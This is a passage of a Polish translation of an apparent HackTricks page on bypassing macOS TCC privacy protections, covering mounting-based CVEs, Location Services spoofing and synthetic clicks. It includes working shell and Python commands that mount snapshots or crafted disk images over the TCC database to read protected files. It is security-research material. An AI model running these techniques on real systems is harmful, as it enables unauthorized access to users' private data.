task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Za pomocą montowania

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — obejście TCC i eskalacja uprawnień za pomocą mount_apfs

**Każdy użytkownik** (nawet nieuprzywilejowany) może utworzyć i zamontować migawkę Time Machine, a następnie **uzyskać dostęp do WSZYSTKICH plików** w tej migawce.\
**Jedynym wymaganym uprawnieniem** jest przyznanie używanej aplikacji (np. `Terminal`) dostępu **do całego dysku** (FDA) (`kTCCServiceSystemPolicyAllfiles`); musi go przyznać administrator.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Bardziej szczegółowe wyjaśnienie można [**znaleźć w oryginalnym raporcie**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 i CVE-2021-30808 — montowanie na pliku TCC

Nawet jeśli plik bazy danych TCC był chroniony, można było **zamontować inny plik na tym katalogu** , zastępując go nowym plikiem TCC.db:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Sprawdź **pełny exploit** w [**oryginalnym opisie**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Jak wyjaśniono w [oryginalnym opisie](https://www.kandji.io/blog/macos-audit-story-part2), ten CVE wykorzystywał `diskarbitrationd`.<sup>[[16]](#references)</sup>

Funkcja `DADiskMountWithArgumentsCommon` z publicznego frameworka `DiskArbitration` przeprowadzała kontrole bezpieczeństwa. Można je jednak ominąć, wywołując bezpośrednio `diskarbitrationd`, a tym samym używając elementów `../` w ścieżce i dowiązań symbolicznych.

Pozwalało to atakującemu montować dowolne woluminy w dowolnej lokalizacji, również na bazie danych TCC, dzięki uprawnieniu `com.apple.private.security.storage-exempt.heritable` procesu `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>rozpoznawanie mowy

Narzędzie **`/usr/sbin/asr`** umożliwiało skopiowanie całego dysku i zamontowanie go w innym miejscu z pominięciem zabezpieczeń TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 – Usługi lokalizacji

Usługi lokalizacji **nie** są przechowywane w bazie danych TCC, tak jak inne usługi. Zarządza nimi `locationd`, który prowadzi własną listę dozwolonych lokalizacji w pliku **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Każdy wpis jest identyfikowany przez klienta (identyfikator pakietu lub ścieżkę do pliku wykonywalnego) i zawiera takie pola jak `Authorized`, `BundleId`, `Executable` i `Registered`.<sup>[[4]](#references)</sup>

Sam plik `clients.plist` jest chroniony przez Sandbox/TCC i nie można go edytować nawet z uprawnieniami roota — ale **`/var/db/locationd/`**. Atakujący działający z uprawnieniami roota mógł więc utworzyć obraz dysku zawierający własny plik `clients.plist` (z własnym plikiem binarnym oznaczonym jako `Authorized`), zamontować go w miejsce katalogu i ponownie uruchomić `locationd`, aby sfałszowana lista dozwolonych lokalizacji zaczęła obowiązywać.<sup>[[3]](#references)</sup>

> [!TIP]
> To ten sam schemat co w opisanych wyżej metodach obejścia TCC za pomocą `hdiutil`/`mount`: chroniony jest *plik* , ale nie *katalog, w którym się znajduje* , więc zamiast pliku podmieniasz cały katalog.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Przez aplikacje uruchamiane przy starcie


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Przez grep

Czasami pliki przechowują poufne informacje, takie jak adresy e-mail, numery telefonów, wiadomości… w niezabezpieczonych lokalizacjach (co Apple uznaje za podatność).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Kliknięcia programowe

To już nie działa, ale [**kiedyś działało**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Inny sposób wykorzystujący [**zdarzenia CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [CVE-2020–9934: Obejście mechanizmu Transparency, Consent, and Control (TCC) w systemie macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Przypadkowe i celowe obchodzenie zabezpieczeń prywatności użytkowników TCC w systemie macOS](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 – obejście zabezpieczeń TCC dotyczących usług lokalizacji (oryginalne zgłoszenie)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Gdzie na świecie jest Carmen Sandiego? Nadużywanie usług lokalizacji w systemie macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs – CVE-2024-44131: obejście TCC umożliwia kradzież danych z iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite – `test_sqllog.c` (zmienne środowiskowe SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple – uprawnienie do zmiennych środowiskowych DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company – Notaryzacja: wzmocnione środowisko wykonawcze](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [W złośliwym oprogramowaniu XCSSET wykryto obejście TCC typu zero-day](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: „Co dzieje się na Twoim Macu, zostaje w iCloud Apple?!” – Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Nowa luka w systemie macOS „powerdir” może umożliwić nieautoryzowany dostęp do danych użytkownika](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Zmiana katalogu domowego i obejście TCC, czyli CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Odtwórz muzykę i omiń TCC, czyli CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Jak obrabować (Fire)foxa](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 — omijanie TCC za pomocą Telegrama w systemie macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji — ujawnianie luk w zabezpieczeniach Apple: audyt diskarbitrationd i storagekitd, część 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle — Objective by the Sea v2.0: syntetyczne kliknięcia i przechwytywanie zdarzeń CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking — dowód koncepcji](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow — ustawianie zmiennych środowiskowych w systemie OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit — CVE-2020-9771: ominięcie TCC i eskalacja uprawnień za pomocą mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit — CVE-2021-30808: ominięcie TCC przez zamontowanie na bazie danych TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Ponad 20 sposobów na ominięcie mechanizmów ochrony prywatności w macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Zwycięstwo przez nokaut nad TCC — ponad 20 nowych sposobów na ominięcie mechanizmów ochrony prywatności w macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Od Spotlighta do Apple Intelligence — wykorzystanie luki zero-day do kradzieży danych zasilających AI w macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
